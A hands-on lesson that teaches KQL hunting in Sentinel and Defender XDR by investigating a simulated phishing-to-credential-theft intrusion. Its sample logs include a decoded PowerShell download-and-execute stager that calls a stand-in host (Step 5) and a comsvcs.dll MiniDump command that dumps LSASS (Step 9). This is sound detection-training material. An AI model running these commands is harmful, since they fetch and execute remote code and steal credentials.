# Lesson 04 - KQL in Microsoft Sentinel and Defender XDR

In lesson 03 you investigated the incident day in Splunk. Now you look at the same day the way a
Microsoft shop does: with **KQL** on Sentinel and Defender XDR tables. You will confirm the endpoint
intrusion, scope the phishing email, and find a second incident that only shows up in the cloud
sign-in logs.

## What you'll learn

- How a KQL query is built: a table, then a pipeline of steps (`where`, `project`, `summarize`, `order by`)
- Which questions each Defender XDR and Sentinel table answers
- How to join tables: alerts with evidence, threat intel with connections, logons with watchlists
- How to decode a hidden PowerShell command inside a query
- How to find a password spray and prove whether it worked
- Why Defender sees more network connections than Sysmon, and why that matters

## Tools

- The **KQL console** ("Logs" page) at http://localhost:5000/kql
- A local **Kusto engine** (Microsoft's Azure Data Explorer emulator). It holds tables with the real
  Sentinel and Defender XDR names and columns, so the KQL you write here also runs in a real workspace.
- PowerShell, only to start and check the lab

## Time

2-3 hours.

## Before you start

1. **Start this lesson's services.** Open PowerShell, go to the lab folder and run the lesson command:

   ```powershell
   cd C:\Users\omara\soc-lab
   .\lab lesson start 04
   ```

   This starts only the services lesson 04 needs (the Kusto engine and the KQL console) and stops the
   others to save memory. It also prepares the data (generates the logs if needed and loads them into
   Kusto). When it prints **Ready** with the URLs, you can begin.

2. **Check what is running.** In the same PowerShell window:

   ```powershell
   .\lab status
   ```

   Look for these lines (other lines may appear too):

   ```
     soclab-kusto                     Up 11 hours
     soclab-soar                      Up About an hour

     Kusto (KQL)     http://localhost:8080   (query it in the console at http://localhost:5000/kql)
     SOAR + KQL      http://localhost:5000    (cases, playbooks, Logs/KQL console)
   ```

   `soclab-kusto` is the database. `soclab-soar` serves the KQL console web page. Both must say `Up`.

3. **Open the console.** In your browser go to http://localhost:5000/kql. On the left is a list of
   tables (click one to see its columns). In the middle is a big text box with an example query.
   Every KQL block in this lesson goes into that box:
   - click in the box, press **Ctrl+A** then **Delete** to clear it,
   - paste the query,
   - click **Run (Ctrl+Enter)** or press **Ctrl+Enter**.

   Above the results you see `N row(s) in X ms`. If something is wrong you get a red error message
   instead. Read it: it usually names the word that confused the engine.

4. **How to read the outputs in this lesson.** The results are shown here as text tables. Long values
   are cut and end with `...`. All times are **UTC**. The scenario day is "yesterday" from when your
   lab data was generated; the outputs below show it as `2026-12-09`. Your date may differ, but every
   time of day will be the same.

> Prefer the terminal? Short queries also run from PowerShell in `C:\Users\omara\soc-lab`, wrapped in
> single quotes: `.\lab kql 'DeviceInfo | summarize Devices = dcount(DeviceName)'` prints `Devices 8`.
> Queries with single quotes inside (for example `_GetWatchlist('Identities')`) are easier in the console.

## New words

| Word | Meaning |
|---|---|
| **KQL** | Kusto Query Language. The query language of Microsoft Sentinel, Defender XDR advanced hunting and Azure Data Explorer. |
| **Sentinel** | Microsoft's cloud SIEM. Its tables have names like `SigninLogs`, `SecurityEvent`, `Syslog`. Time column: `TimeGenerated`. |
| **Defender XDR** | Microsoft's EDR/XDR. Its tables start with `Device`, `Email` or `Alert`. Time column: `Timestamp`. |
| **Table / column / row** | A table is one kind of log (for example process starts). A row is one event. A column is one field of every event. |
| **Operator** | One step of a query after a pipe `\|`, such as `where` (filter) or `summarize` (count). |
| **Function / parser** | A saved query you call by name. The lab has `Sysmon()`, `SystemEvents()` and `_GetWatchlist()`. |
| **Watchlist** | A small list you upload to Sentinel (VIP users, important servers) and join to your logs. |
| **Threat intelligence (TI)** | Known-bad indicators (domains, IPs, file hashes) from a feed. Table `ThreatIntelligenceIndicator`. |
| **Join** | Combining two tables by a shared column, like matching a domain in TI with the same domain in network logs. |
| **`let`** | Gives a name to a value or a sub-query so you can use it later in the same query. |

---

### Step 1 - See what is in the workspace

**The idea.** Before you hunt, you need to know which logs you have. In Sentinel each log source is a
table. The lab's Kusto engine holds three groups of tables: **Defender XDR** tables (`Device*`,
`Email*`, `Alert*`), **Sentinel** tables (`SigninLogs`, `SecurityEvent`, `Event`, `Syslog`,
`ThreatIntelligenceIndicator`, `SecurityAlert`, `SecurityIncident`, `Watchlist`), and **custom logs**
whose names end in `_CL` (Zeek and Suricata network data, used in lessons 05-07).

**What we're going to do.** Count the rows in every table with one query.

**Do it.** In the KQL console (http://localhost:5000/kql), clear the box, paste, press Ctrl+Enter:

```kql
union withsource=TableName *
| summarize Rows = count() by TableName
| order by Rows desc
```
<!-- expect: DeviceProcessEvents; SigninLogs; Zeek_Conn_CL; 2171 -->

**What you should see.** `26 row(s)`, starting like this (trimmed):

```
TableName                    Rows
---------------------------  ----
Suricata_CL                  6756
Zeek_Conn_CL                 4333
Event                        2868
DeviceNetworkEvents          2171
Zeek_Files_CL                2146
...
DeviceProcessEvents          582
...
SigninLogs                   92
...
AlertInfo                    6
SecurityIncident             6
Zeek_Notice_CL               3
```

**What just happened.** `union *` stacked every table on top of each other, and `withsource=TableName`
added a column saying which table each row came from. Then you counted rows per table. You now have a
map of the workspace: 26 tables, from 6,756 Suricata rows down to 3 Zeek notices.

Two more ways to see the same thing:
- The left sidebar of the console lists every table; click a table name to see its columns.
  Under **Functions** it lists the lab's three saved queries: `Sysmon()`, `SystemEvents()` and
  `_GetWatchlist()`. You will use all three.
- The management command `.show tables` lists table names. Commands that start with a dot are
  management commands. They work in the console, but not inside a normal query:

```kql norun
.show tables
```

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `union` | Combines rows from several tables into one result. |
| `withsource=TableName` | Adds a column called `TableName` holding the source table of each row. |
| `*` | "Every table in the database". |
| `\|` | The pipe. Sends the result of the left side into the next step. |
| `summarize Rows = count() by TableName` | Groups the rows by table and counts each group. `Rows =` names the count column. |
| `order by Rows desc` | Sorts the result, biggest first (`desc` = descending; `asc` = ascending). |

**How this leads to the next step.** You know the table names. Before you query a table you need to
know its **columns**, so the next step looks inside the most important Defender table.

---

### Step 2 - Schema first: the columns of DeviceProcessEvents

**The idea.** `DeviceProcessEvents` is Defender's record of every process that started: one row per
process, with the process, its parent, the user and file details. It is the Defender twin of Sysmon
event 1. The **schema** is the list of column names and their types. Typing a wrong column name is the
most common KQL error, so look at the schema first.

**What we're going to do.** List every column of `DeviceProcessEvents` and find the columns for the
parent process and for the file's built-in name (which reveals a renamed program).

**Do it.** In the KQL console:

```kql
DeviceProcessEvents
| getschema
| project ColumnName, ColumnType
```
<!-- expect: InitiatingProcessFileName; InitiatingProcessCommandLine; ProcessVersionInfoOriginalFileName -->

**What you should see.** `32 row(s)` (trimmed):

```
ColumnName                          ColumnType
----------------------------------  ----------
TimeGenerated                       datetime
Timestamp                           datetime
DeviceName                          string
FileName                            string
FolderPath                          string
SHA256                              string
ProcessCommandLine                  string
AccountName                         string
ProcessVersionInfoOriginalFileName  string
ProcessVersionInfoCompanyName       string
ProcessVersionInfoProductName       string
ProcessVersionInfoFileDescription   string
InitiatingProcessFileName           string
InitiatingProcessFolderPath         string
InitiatingProcessCommandLine        string
InitiatingProcessId                 long
InitiatingProcessParentFileName     string
...
```

**What just happened.** Every column name tells you whose data it is:

- **The process itself:** `FileName`, `FolderPath`, `ProcessCommandLine`, `SHA256`, `AccountName`.
- **The parent** (the process that started it): every column starting with `InitiatingProcess`
  (`InitiatingProcessFileName`, `...FolderPath`, `...CommandLine`, `...Id`). The **grandparent** is
  `InitiatingProcessParentFileName`.
- **PE metadata** (details written inside the .exe file when it was built):
  `ProcessVersionInfoOriginalFileName`, `...CompanyName`, `...ProductName`, `...FileDescription`.
  If the name on disk (`FileName`) differs from `ProcessVersionInfoOriginalFileName`, someone renamed the file.
  Attackers rename tools (for example PsExec to `pe.exe`) to dodge name-based rules.

Notice the table has both `Timestamp` (Defender's name) and `TimeGenerated` (Sentinel's name).
Defender tables streamed into Sentinel have both, and so do the lab's tables.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `DeviceProcessEvents` | The table to read. Table names are case-sensitive. |
| `getschema` | Instead of rows, returns one row per column: name, type and more. Works on any table or query. |
| `project ColumnName, ColumnType` | Keeps only these two columns of the result (like `table` in SPL). |

**How this leads to the next step.** You can read the table now. But before hunting yourself, check
what Defender already flagged: its alerts are the fastest start of any investigation.

---

### Step 3 - What Defender already told us

**The idea.** Defender raises **alerts** and stores them in two tables. `AlertInfo` has one row per alert
(title, severity, category). `AlertEvidence` has one row per thing involved in an alert (a device, a
user, a file). To see "which alert, on which device, for which user" you must **join** them on the
shared column `AlertId`.

**What we're going to do.** List every Defender alert with its severity, category, device and account,
then decide which one is unrelated noise.

**Do it.** In the KQL console:

```kql
AlertInfo
| join kind=inner (AlertEvidence
    | where EntityType in ("Machine", "User")
    | project AlertId, EntityType, DeviceName, AccountName) on AlertId
| summarize Devices = make_set_if(DeviceName, isnotempty(DeviceName)),
            Accounts = make_set_if(AccountName, isnotempty(AccountName))
    by Timestamp, Title, Severity, Category
| order by Timestamp asc
```
<!-- expect: Possible credential dumping via comsvcs.dll; Suspicious service installation (PsExec); Event log was cleared; CouponFinder -->

**What you should see.** `6 row(s)`:

```
Timestamp             Title                                                        Severity  Category          Devices                         Accounts
--------------------  -----------------------------------------------------------  --------  ----------------  ------------------------------  -------------
2026-12-09T09:31:50Z  Suspicious PowerShell command line                           Medium    Execution         ["ws-fin-07.meridian.local"]    ["j.harlow"]
2026-12-09T10:11:45Z  Attempt to turn off Microsoft Defender Antivirus protection  Medium    DefenseEvasion    ["ws-fin-07.meridian.local"]    ["j.harlow"]
2026-12-09T10:15:12Z  Possible credential dumping via comsvcs.dll                  High      CredentialAccess  ["ws-fin-07.meridian.local"]    ["j.harlow"]
2026-12-09T10:38:32Z  Suspicious service installation (PsExec)                     Medium    LateralMovement   ["srv-file-01.meridian.local"]  ["m.reyes"]
2026-12-09T11:55:55Z  Event log was cleared                                        Medium    DefenseEvasion    ["srv-file-01.meridian.local"]  ["system"]
2026-12-09T14:02:11Z  PUA: Bundled software detected (CouponFinder)                Low       UnwantedSoftware  ["ws-sales-11.meridian.local"]  ["t.brennan"]
```

**What just happened.** Five alerts tell **one story across two hosts**: suspicious PowerShell on
ws-fin-07 (09:31:50), an attempt to switch off antivirus (10:11:45), credential dumping (**High**,
10:15:12), then a PsExec service on srv-file-01 under the admin account m.reyes (10:38:32), and the
event log cleared there (11:55:55).

The sixth, **CouponFinder on ws-sales-11** (Low, 14:02:11), is unrelated noise: bundled adware, a
separate low-priority ticket.

Defender raised these alerts hours before anyone looked. Triage speed matters more than having alerts.
(The `Category` values use Defender's older names such as `DefenseEvasion`; ATT&CK v18+ calls these
tactics Stealth / Defense Impairment.)

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `AlertInfo` | Left table: one row per alert. |
| `join kind=inner ( ... ) on AlertId` | Matches each alert with the evidence rows that have the same `AlertId`. `inner` keeps only alerts that have matching evidence. |
| `AlertEvidence \| where EntityType in ("Machine", "User")` | Inside the brackets: the right table, filtered to device and user evidence only. `in (...)` means "equals any of these". |
| `project AlertId, EntityType, DeviceName, AccountName` | Keeps only the columns we need from the evidence. |
| `make_set_if(DeviceName, isnotempty(DeviceName))` | Builds a list of distinct device names, skipping empty ones. |
| `Devices = ...`, `Accounts = ...` | Names the two new list columns. |
| `by Timestamp, Title, Severity, Category` | One output row per alert. |
| `order by Timestamp asc` | Oldest first, so you read the story in order. |

**How this leads to the next step.** The first alert is "Suspicious PowerShell" on ws-fin-07 at
09:31:50. Next, look at every process that started on that machine in the minutes around it.

---

### Step 4 - Initial access in Defender data

**The idea.** A **process chain** is "who started whom": Outlook starts Excel, Excel starts a shell, and so
on. Normal Excel never starts a command shell, so a chain shows you how the attacker got in.
To look at a short time window you need a time filter. The scenario day lies in the past, so instead of
"the last hour" you compute the start of that day and add hours and minutes.

**What we're going to do.** Show every process created on ws-fin-07 between 09:31 and 09:33 UTC, with
its parent and command line.

**Do it.** In the KQL console:

```kql
let day = startofday(toscalar(DeviceProcessEvents | summarize min(Timestamp)));
DeviceProcessEvents
| where DeviceName == "ws-fin-07.meridian.local"
| where Timestamp between (day + 9h + 31m .. day + 9h + 33m)
| project Timestamp, InitiatingProcessFileName, FileName, ProcessCommandLine, AccountName
| order by Timestamp asc
```
<!-- expect: OUTLOOK.EXE; EXCEL.EXE; Q4_Payroll_Adjustment.xlsm; schtasks.exe; msteamsupd.exe -->

**What you should see.** `5 row(s)` (command lines cut):

```
Timestamp               InitiatingProcessFileName  FileName        ProcessCommandLine                                                     AccountName
----------------------  -------------------------  --------------  ---------------------------------------------------------------------  -----------
2026-12-09T09:31:22Z    OUTLOOK.EXE                EXCEL.EXE       "C:\Program Files\...\EXCEL.EXE" "C:\Users\j.harlow\...\Q4_Payroll...  j.harlow
2026-12-09T09:31:40Z    EXCEL.EXE                  cmd.exe         C:\Windows\System32\cmd.exe /c powershell -nop -w hidden -enc SQBFA...  j.harlow
2026-12-09T09:31:40.6Z  cmd.exe                    powershell.exe  powershell  -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA...  j.harlow
2026-12-09T09:31:55Z    powershell.exe             schtasks.exe    "C:\Windows\system32\schtasks.exe" /create /tn "\Microsoft\Windows...  j.harlow
2026-12-09T09:32:03Z    powershell.exe             msteamsupd.exe  "C:\Users\j.harlow\AppData\Roaming\Microsoft\Teams\update\msteams...  j.harlow
```

Hover over a cell in the console to see the full value. The full Excel command line ends in
`...\Content.Outlook\8XK2QJ4M\Q4_Payroll_Adjustment.xlsm`, which means the file was opened straight
from an Outlook attachment.

**What just happened.** Read each row as "parent started child". The chain is:

`OUTLOOK.EXE > EXCEL.EXE (Q4_Payroll_Adjustment.xlsm) > cmd.exe > powershell.exe (-nop -w hidden -enc) > schtasks.exe`
and `powershell.exe > msteamsupd.exe`.

A macro in the attachment ran a hidden, encoded PowerShell command. PowerShell then created a scheduled
task (persistence) and started a new program, `msteamsupd.exe`, from the user's AppData folder. This is
the same chain you built from Sysmon in lesson 03: two data sources agree.

Watch out: `==` compares exact text and has **no wildcards**. This finds nothing (0 rows), because no
file is literally called `power*`:

```kql norun
DeviceProcessEvents
| where FileName == "power*"
```

Use `startswith "power"`, `endswith`, `contains` or `has` instead. And `==` is case-sensitive while `=~`
is not: `FileName =~ "excel.exe"` finds `EXCEL.EXE`, `FileName == "excel.exe"` does not.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `let day = ...;` | Names a value `day` for use below. A `let` line ends with `;`. |
| `toscalar(DeviceProcessEvents \| summarize min(Timestamp))` | Runs a small query (the earliest timestamp in the table) and turns its single result into one value. |
| `startofday(...)` | Rounds that time down to midnight, so `day` = 00:00 UTC of the scenario day. |
| `where DeviceName == "ws-fin-07.meridian.local"` | Keeps one device. Defender stores `DeviceName` as a lower-case full name (FQDN). |
| `where Timestamp between (A .. B)` | Keeps rows with a time from A to B, both included. |
| `day + 9h + 31m` | Midnight plus 9 hours 31 minutes = 09:31. `h`, `m`, `s` are time units. |
| `project Timestamp, InitiatingProcessFileName, ...` | Chooses the columns to show, in this order. |
| `order by Timestamp asc` | Oldest first. |

**How this leads to the next step.** The PowerShell command is hidden behind `-enc SQBFAFgA...`. You
can't judge it until you read it, so the next step decodes it inside KQL.

---

### Step 5 - Decode the hidden command inside KQL

**The idea.** `-enc` (short for `-EncodedCommand`) lets PowerShell take its command as **base64** text.
Attackers use it to hide what they run. Base64 is not encryption: anyone can decode it. There is one
trap: PowerShell encodes the text as **UTF-16LE**, where every normal letter takes two bytes, the letter
and a zero byte (`I` = `73, 0`). KQL's `base64_decode_tostring()` expects UTF-8 (one byte per letter),
so it gives you letters with invisible zero characters between them.

**What we're going to do.** First see the problem, then fix it by decoding to bytes, removing the zeros
and turning the rest back into text.

**Do it.** In the KQL console, run the first query (it shows the problem):

```kql
DeviceProcessEvents
| where FileName =~ "powershell.exe" and ProcessCommandLine has " -enc "
| extend Encoded = extract(@"-enc\s+([A-Za-z0-9+/=]+)", 1, ProcessCommandLine)
| extend Ugly = base64_decode_tostring(Encoded)
| project FirstBytes = array_slice(base64_decode_toarray(Encoded), 0, 7), UglyLength = strlen(Ugly), SearchWorks = Ugly contains "DownloadString"
```
<!-- expect: 174 -->

Then clear the box and run the fix:

```kql
DeviceProcessEvents
| where FileName =~ "powershell.exe" and ProcessCommandLine has " -enc "
| extend Encoded = extract(@"-enc\s+([A-Za-z0-9+/=]+)", 1, ProcessCommandLine)
| extend Bytes = base64_decode_toarray(Encoded)
| mv-apply b = Bytes to typeof(int) on (where b != 0 | summarize Chars = make_list(b))
| project Timestamp, DeviceName, Decoded = make_string(Chars)
```
<!-- expect: DownloadString; files.dropzone-share.test/a.ps1 -->

**What you should see.** First query, `1 row(s)`:

```
FirstBytes                    UglyLength  SearchWorks
----------------------------  ----------  -----------
[73,0,69,0,88,0,32,0]         174         false
```

Second query, `1 row(s)`:

```
Timestamp               DeviceName                Decoded
----------------------  ------------------------  ---------------------------------------------------------------------------------------
2026-12-09T09:31:40.6Z  ws-fin-07.meridian.local  IEX (New-Object Net.WebClient).DownloadString('http://files.dropzone-share.test/a.ps1')
```

**What just happened.** The first result proves the problem: the bytes are `I`, 0, `E`, 0, `X`, 0,
space, 0. The "ugly" string is 174 characters, twice the real length, and a search for `DownloadString`
in it fails (`false`), because the zero characters sit between the letters. In the console the
zeros are invisible, which makes this bug easy to miss.

The second result is the real command: `IEX (New-Object Net.WebClient).DownloadString('http://files.dropzone-share.test/a.ps1')`.
It downloads a script from `files.dropzone-share.test` and runs it in memory (`IEX` = Invoke-Expression).
That is a **stager**: a small first step that fetches the real malware. Dropping zero bytes is safe here
because the text is plain ASCII.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `FileName =~ "powershell.exe"` | `=~` is case-insensitive equals. |
| `ProcessCommandLine has " -enc "` | `has` matches a whole word (term). Faster than `contains`, which matches any substring. |
| `extend Encoded = ...` | Adds a new column `Encoded`. |
| `extract(@"-enc\s+([A-Za-z0-9+/=]+)", 1, ProcessCommandLine)` | Regex: after `-enc` and spaces, capture the base64 characters. `1` = return capture group 1. `@"..."` is a verbatim string, so `\s` needs no extra escaping. |
| `base64_decode_tostring(Encoded)` | Decodes base64 to text, assuming UTF-8. Wrong for PowerShell. |
| `base64_decode_toarray(Encoded)` | Decodes base64 to a list of byte values (numbers 0-255). |
| `array_slice(list, 0, 7)` | Items 0 to 7 of a list: the first 8 bytes. |
| `strlen(Ugly)` | Length of a string. |
| `mv-apply b = Bytes to typeof(int) on ( ... )` | Runs the sub-query in brackets on each row's byte list, treating each item as an integer `b`. |
| `where b != 0` | Inside mv-apply: drops the zero bytes. |
| `summarize Chars = make_list(b)` | Inside mv-apply: collects the remaining bytes back into a list. |
| `make_string(Chars)` | Turns a list of character codes into text. |

**How this leads to the next step.** You now have two attacker domains in hand:
`files.dropzone-share.test` (from the decoded command) and the beacon of `msteamsupd.exe`. Threat
intelligence can tell you whether they are known bad, and which devices talked to them.

---

### Step 6 - Threat intel join: who talked to known-bad domains?

**The idea.** `ThreatIntelligenceIndicator` holds indicators from TI feeds: domains, IPs and file hashes,
each with a `ThreatType` (what it is) and a `ConfidenceScore`. `DeviceNetworkEvents` holds every network
connection Defender saw, with the domain in `RemoteUrl`. Joining the two on the domain answers "which of
my devices talked to something known bad?"

**What we're going to do.** Join TI domains with Defender network events and count connections per
domain, device and process.

**Do it.** In the KQL console:

```kql
ThreatIntelligenceIndicator
| where Active and isnotempty(DomainName)
| join kind=inner (DeviceNetworkEvents | where isnotempty(RemoteUrl)) on $left.DomainName == $right.RemoteUrl
| summarize Connections = count(), FirstSeen = min(Timestamp), LastSeen = max(Timestamp)
    by DomainName, DeviceName, InitiatingProcessFileName, ThreatType
```
<!-- expect: sync.cloudmetrics-api.test; 867; files.dropzone-share.test; QuillBeacon C2 -->

**What you should see.** `2 row(s)`:

```
DomainName                  DeviceName                InitiatingProcessFileName  ThreatType          Connections  FirstSeen               LastSeen
--------------------------  ------------------------  -------------------------  ------------------  -----------  ----------------------  ---------------------------
files.dropzone-share.test   ws-fin-07.meridian.local  powershell.exe             QuillBeacon stager  2            2026-12-09T09:31:43.2Z  2026-12-09T09:31:46Z
sync.cloudmetrics-api.test  ws-fin-07.meridian.local  msteamsupd.exe             QuillBeacon C2      867          2026-12-09T09:32:05Z    2026-12-09T23:58:13.515106Z
```

**What just happened.** Two indicators matched, both on ws-fin-07 only:

- `files.dropzone-share.test`, the **QuillBeacon stager**: powershell.exe connected twice at 09:31:43 and
  09:31:46 (the script download, then the implant download).
- `sync.cloudmetrics-api.test`, the **QuillBeacon C2** (command and control server): `msteamsupd.exe`
  connected **867 times** from 09:32:05 until 23:58. That is the implant "phoning home" all day.

The malware family has a name now (QuillBeacon), and the process that beacons is `msteamsupd.exe`.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `where Active and isnotempty(DomainName)` | Keeps active indicators that are domains. `Active` is true/false, so it needs no `== true`. |
| `join kind=inner ( ... )` | Joins with the network events in brackets. |
| `DeviceNetworkEvents \| where isnotempty(RemoteUrl)` | Only connections where Defender recorded a domain name. |
| `on $left.DomainName == $right.RemoteUrl` | The two tables call the domain by different names. `$left` is the table before `join`, `$right` the one in brackets. |
| `count()` | Number of matching connections. |
| `min(Timestamp)`, `max(Timestamp)` | First and last connection. |
| `by DomainName, DeviceName, InitiatingProcessFileName, ThreatType` | One row per domain + device + process + threat type. |

**How this leads to the next step.** You know the implant's process. Its file hash is the strongest
indicator of all. Did the same file land on any other device?

---

### Step 7 - Where did the implant file land?

**The idea.** A **SHA256 hash** is a fingerprint of a file's content: same content, same hash, whatever
the file is called. `DeviceFileEvents` records file creations and changes with their hash. Searching
for a hash across all devices tells you whether malware spread.

**What we're going to do.** Look up the implant's SHA256 in `DeviceFileEvents`. The TI table lists it
as `QuillBeacon implant`, and it is the hash of `msteamsupd.exe`.

**Do it.** In the KQL console:

```kql
DeviceFileEvents
| where SHA256 == "88a8cccf1402de2accc7ff68c028b073e5d2357421d20f83a95ce9c17a372987"
| project Timestamp, DeviceName, FolderPath, InitiatingProcessFileName
```
<!-- expect: ws-fin-07.meridian.local; msteamsupd.exe; powershell.exe -->

**What you should see.** `1 row(s)`:

```
Timestamp               DeviceName                FolderPath                                                                   InitiatingProcessFileName
----------------------  ------------------------  ---------------------------------------------------------------------------  -------------------------
2026-12-09T09:31:47.5Z  ws-fin-07.meridian.local  C:\Users\j.harlow\AppData\Roaming\Microsoft\Teams\update\msteamsupd.exe     powershell.exe
```

**What just happened.** The implant was written **once**, by powershell.exe on ws-fin-07 at 09:31:47,
one second after the download you saw in Step 6. One device only: the malware did not spread by
copying itself. (The attacker moved on with stolen credentials instead, as the alerts in Step 3 hinted.)

The folder is a trick: `...\Microsoft\Teams\update\` sounds legitimate, but the real Teams client
lives under `C:\Program Files\WindowsApps\`.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `DeviceFileEvents` | Defender's file activity table (created, modified, renamed). |
| `where SHA256 == "88a8...2987"` | Exact match on the hash. A hash is lower-case hex, so `==` is fine. |
| `project Timestamp, DeviceName, FolderPath, InitiatingProcessFileName` | When, where, full path, and which process wrote the file. |

**How this leads to the next step.** The attack started with an email. Was j.harlow the only
recipient? The next step scopes the phishing campaign.

---

### Step 8 - Scope the phishing email

**The idea.** **Scoping** means finding every user, mailbox and device affected, not just the first one.
`EmailEvents` has one row per delivered message per recipient (where it went: Inbox or Junk).
`EmailAttachmentInfo` has one row per attachment. Both share `NetworkMessageId`, the message's ID.

**What we're going to do.** Find who received the `.xlsm` attachment and where each copy was delivered,
then check on which devices it was actually opened.

**Do it.** In the KQL console, first the recipients:

```kql
EmailAttachmentInfo
| where FileName endswith ".xlsm"
| join kind=inner (EmailEvents
    | project NetworkMessageId, RecipientEmailAddress, DeliveryAction, DeliveryLocation, Subject) on NetworkMessageId, RecipientEmailAddress
| project Timestamp, SenderFromAddress, RecipientEmailAddress, DeliveryAction, DeliveryLocation, FileName, SHA256
```
<!-- expect: j.harlow@meridianfreight.com; s.ibrahim@meridianfreight.com; Junked; l.moreau@meridianfreight.com -->

Then clear the box and check who opened it:

```kql
DeviceProcessEvents
| where FileName =~ "EXCEL.EXE" and ProcessCommandLine has "Q4_Payroll_Adjustment.xlsm"
| project Timestamp, DeviceName, AccountName
```
<!-- expect: ws-fin-07.meridian.local; j.harlow -->

**What you should see.** First query, `5 row(s)` (SHA256 cut):

```
Timestamp               SenderFromAddress                        RecipientEmailAddress            DeliveryAction  DeliveryLocation  FileName                    SHA256
----------------------  ---------------------------------------  -------------------------------  --------------  ----------------  --------------------------  ----------------
2026-12-09T09:12:07Z    payroll-notice@meridian-freight-hr.test  j.harlow@meridianfreight.com     Delivered       Inbox/folder      Q4_Payroll_Adjustment.xlsm  f709218d3ab6...
2026-12-09T09:12:07.8Z  payroll-notice@meridian-freight-hr.test  p.nakamura@meridianfreight.com   Delivered       Inbox/folder      Q4_Payroll_Adjustment.xlsm  f709218d3ab6...
2026-12-09T09:12:08.6Z  payroll-notice@meridian-freight-hr.test  d.whitfield@meridianfreight.com  Delivered       Inbox/folder      Q4_Payroll_Adjustment.xlsm  f709218d3ab6...
2026-12-09T09:12:09.4Z  payroll-notice@meridian-freight-hr.test  s.ibrahim@meridianfreight.com    Delivered       Inbox/folder      Q4_Payroll_Adjustment.xlsm  f709218d3ab6...
2026-12-09T09:12:10.2Z  payroll-notice@meridian-freight-hr.test  l.moreau@meridianfreight.com     Junked          Junk folder       Q4_Payroll_Adjustment.xlsm  f709218d3ab6...
```

Second query, `1 row(s)`:

```
Timestamp             DeviceName                AccountName
--------------------  ------------------------  -----------
2026-12-09T09:31:22Z  ws-fin-07.meridian.local  j.harlow
```

**What just happened.** **Five recipients.** Four copies were `Delivered` to the inbox (j.harlow,
p.nakamura, d.whitfield, s.ibrahim) and one was `Junked` (l.moreau). The attachment was opened only on
**ws-fin-07 by j.harlow** at 09:31:22, nineteen minutes after delivery.

Response: purge the message from all five mailboxes (they share one `NetworkMessageId`), warn the other
three inbox users not to open it, and block the sender domain `meridian-freight-hr.test` (a look-alike
of the real `meridianfreight.com`).

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `where FileName endswith ".xlsm"` | Attachments whose name ends in `.xlsm` (Excel with macros). |
| `join kind=inner (EmailEvents \| project ...)` | Adds delivery details from `EmailEvents`. |
| `on NetworkMessageId, RecipientEmailAddress` | Join on two columns: same message **and** same recipient. With one column, every attachment row would match all five recipients. |
| `DeliveryAction` / `DeliveryLocation` | What the mail filter did (Delivered, Junked, Blocked) and where the message went. |
| `FileName =~ "EXCEL.EXE" and ProcessCommandLine has "Q4_Payroll_Adjustment.xlsm"` | Excel processes that opened this exact file name. `and` requires both conditions. |

**How this leads to the next step.** After getting in, the attacker dumped credentials (the **High**
alert in Step 3 at 10:15). The next step looks at that event in two different data sources.

---

### Step 9 - Same event, two sources: the LSASS access

**The idea.** **LSASS** (`lsass.exe`) is the Windows process that holds logged-on users' credentials in
memory. Opening it with full access is how tools like Mimikatz, or the built-in `comsvcs.dll MiniDump`
trick, steal passwords. Defender records this in `DeviceEvents` with `ActionType == "OpenProcessApiCall"`.
Sysmon records it as event 10 (ProcessAccess). In Sentinel, Sysmon events land in the `Event` table as
XML; the lab's `Sysmon` function parses that XML into normal columns (`SourceImage`, `TargetImage`, ...).

**What we're going to do.** Find the LSASS access once in Defender data and once through the `Sysmon`
parser, and compare what each shows.

**Do it.** In the KQL console, first Defender:

```kql
DeviceEvents
| where ActionType == "OpenProcessApiCall" and FileName =~ "lsass.exe"
| project Timestamp, DeviceName, InitiatingProcessFileName, InitiatingProcessCommandLine, AdditionalFields
```
<!-- expect: rundll32.exe; comsvcs.dll; 2097151 -->

Then Sysmon:

```kql
Sysmon
| where EventID == 10 and TargetImage endswith "lsass.exe"
| project TimeGenerated, Computer, SourceImage, TargetImage, GrantedAccess, CallTrace
```
<!-- expect: rundll32.exe; 0x1FFFFF; comsvcs.dll -->

**What you should see.** Defender, `1 row(s)`:

```
Timestamp               DeviceName                InitiatingProcessFileName  InitiatingProcessCommandLine                                                       AdditionalFields
----------------------  ------------------------  -------------------------  ---------------------------------------------------------------------------------  ------------------------
2026-12-09T10:15:03.6Z  ws-fin-07.meridian.local  rundll32.exe               rundll32.exe  C:\Windows\System32\comsvcs.dll, MiniDump 724 C:\Users\Public\lsass.dmp full  {"DesiredAccess":2097151}
```

Sysmon, `1 row(s)` (CallTrace cut):

```
TimeGenerated           Computer                  SourceImage                       TargetImage                    GrantedAccess  CallTrace
----------------------  ------------------------  --------------------------------  -----------------------------  -------------  -------------------------------------------------------------
2026-12-09T10:15:03.6Z  WS-FIN-07.meridian.local  C:\Windows\System32\rundll32.exe  C:\Windows\System32\lsass.exe  0x1FFFFF       C:\Windows\SYSTEM32\ntdll.dll+9d4c4|...|C:\Windows\System32\comsvcs.dll+3c9a2|...
```

**What just happened.** Both show **rundll32 opening LSASS at 10:15:03 on ws-fin-07**. Each source adds
something:

- **Defender** gives the full command line of the process doing it:
  `comsvcs.dll, MiniDump 724 C:\Users\Public\lsass.dmp full` (dump process 724, which is LSASS, to a file).
  It stores the access rights as a decimal number in `AdditionalFields.DesiredAccess`:
  2097151 = 0x1FFFFF = PROCESS_ALL_ACCESS.
- **Sysmon** gives the same rights in hex (`GrantedAccess 0x1FFFFF`) and the **CallTrace**: the DLLs on
  the call stack. `comsvcs.dll` in that stack is the fingerprint of the MiniDump technique.

Note the device name style: Defender writes `ws-fin-07.meridian.local` (lower case), Sysmon writes
`WS-FIN-07.meridian.local`. Use `=~` or `tolower()` when you compare across sources.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `DeviceEvents` | Defender's "everything else" table: many event types, told apart by `ActionType`. |
| `ActionType == "OpenProcessApiCall"` | One process opened another process (via the OpenProcess API). |
| `FileName =~ "lsass.exe"` | In this event, `FileName` is the **target** process. |
